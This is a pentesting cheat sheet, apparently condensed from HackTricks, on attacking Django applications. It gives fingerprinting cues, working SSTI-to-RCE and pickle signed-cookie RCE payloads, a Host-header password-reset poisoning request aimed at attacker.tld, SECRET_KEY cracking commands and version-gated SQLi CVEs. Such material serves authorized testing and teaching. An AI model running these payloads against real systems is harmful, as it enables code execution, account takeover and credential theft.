# Django

`network-services-pentesting/pentesting-web/django.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/django.md)

> Django fingerprinting and attack surface: Host-header/password-reset poisoning, DTL SSTI->RCE and data dump, pickle signed-cookie RCE on leaked SECRET_KEY, DEBUG-page leaks, cache cross-user reuse, pickle FileBasedCache RCE, and version-gated SQLi CVEs.

## Fire when you see (fingerprints)
- csrftoken / sessionid cookies; sessionid as long signed blob (client-side session)
- Technical 404 page: 'Using the URLconf defined in ... Django tried these URL patterns' + 'because you have DEBUG = True'
- Technical 500 page: traceback with Local vars, Request information (GET/POST/FILES/COOKIES/META), Settings block
- /static/admin/css/base.css (hash fingerprints version), /admin/ login, X-Frame-Options error page
- Server: ... PHP-less Python/WSGI/ASGI (Gunicorn/uWSGI) headers in request.META leaks
- TemplateSyntaxError / SuspiciousOperation in responses


## Detection
- Version fingerprint via /static/admin/css/base.css hashes, package metadata leaks, debug tracebacks, X-Frame-Options error page
- DEBUG probe: request random path + malformed input (wrong types, missing params, bad JSON) to trigger 404/500 technical pages
- SSTI probe: {{7*7}} -> 49; polyglot ${{<%[%'"}}%  as crash-or-render probe (DTL raises TemplateSyntaxError/500 while still proving eval)
- Host poisoning: POST /accounts/password/reset/ with Host + X-Forwarded-Host: attacker.tld, watch reset/absolute links for injected host
- Signed-cookie recon: long signed sessionid -> test SECRET_KEY with badsecrets
- Cache reuse: compare authenticated response reuse under same cache key across two controlled identities (missing Vary: Authorization)


## Exploitation
- DTL SSTI -> RCE: {{''.__class__.mro()[1].__subclasses__()[438]('id',shell=True,stdout=-1).communicate()[0]}} (or iterate until cls.__name__=='Popen')
- SSTI data exfil when RCE blocked: {{users.values}} dumps every column via QuerySet.values() coercion to dicts (emails/flags/passwords)
- Host header password-reset poisoning when code reads request.META['HTTP_HOST'] or trusts HTTP_X_FORWARDED_HOST in custom middleware (bypasses ALLOWED_HOSTS)
- Pickle signed-cookie RCE: signed_cookies backend + PickleSerializer + leaked SECRET_KEY -> craft __reduce__ payload with signing.dumps
- Pickle FileBasedCache RCE: writable non-sticky cache dir lets a user swap a foreign 0600 .djcache file -> code exec on deserialize
- xhtml2pdf/ReportLab RCE via triple brackets [[[ ... ]]] (CVE-2023-33733)
- GeoDjango spatial lookup raster str/dict -> GDAL outbound fetch / file write (SSRF-ish)
- SQLi via attacker-controlled field/alias/JSON keys into values()/annotate()/alias()/HasKey


## Escalation
- SSTI -> RCE as WSGI worker, or -> full DB column dump (values())
- SECRET_KEY leak -> immediate pickle-cookie RCE
- DEBUG=True 500 page -> unredacted frame locals/POST passwords (SafeExceptionReporterFilter inactive when DEBUG True)
- Cache poisoning/reuse -> cross-user response + sensitive cookie disclosure


## Bypasses
- ASGI header aliasing: proxy strips X-Forwarded-Host but forwards X_Forwarded_Host -> same request.META key reaches app (patched: underscores ignored in ASGI)
- ALLOWED_HOSTS bypassed when host read directly from request.META instead of request.get_host()
- DTL blocks __import__ but Python object graph reachable via ''.__class__.mro()[1].__subclasses__()
- DEBUG redaction only hides names matching API/KEY/PASS/SECRET/SIGNATURE/TOKEN/AUTH/HTTP_COOKIE - other settings visible


## Payloads
```
{{7*7}}
{{users.values}}
{{''.__class__.mro()[1].__subclasses__()[438]('id',shell=True,stdout=-1).communicate()[0]}}
POST /accounts/password/reset/ Host: attacker.tld + X-Forwarded-Host: attacker.tld
signing.dumps(RCE(),key=b'SECRET_KEY',serializer=PickleSerializer) where RCE.__reduce__ returns (os.system,('id>/tmp/pwned',))
badsecrets --url https://target/ ; badsecrets '<sessionid>'
```


## Tools
- badsecrets (test Django signed cookies for weak/known SECRET_KEY)
- Metasploit-adjacent manual SSTI automation (save marker payload in profile field, render via AJAX /likes/<id>, parse title="...")


## Notes
- Version-gated CVEs: CVE-2025-48432 (log injection via request.path), CVE-2025-57833 (SQLi FilteredRelation aliases), CVE-2024-42005 (SQLi values()/values_list on JSONField), CVE-2024-53908 (SQLi HasKey on Oracle); CVE-2024-41989/41990/41991 rendering resource DoS (floatformat/urlize)
- FileBasedCache uses derived .djcache filenames; creating arbitrary filename is NOT read - need identified cache key + read path + different consuming identity for cross-user claim
- HackerOne #1415436 = reproducible SQLite-cache deserialization RCE


## Related
- reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
- cache-deception/
- deserialization/README.md
- ssrf-server-side-request-forgery/

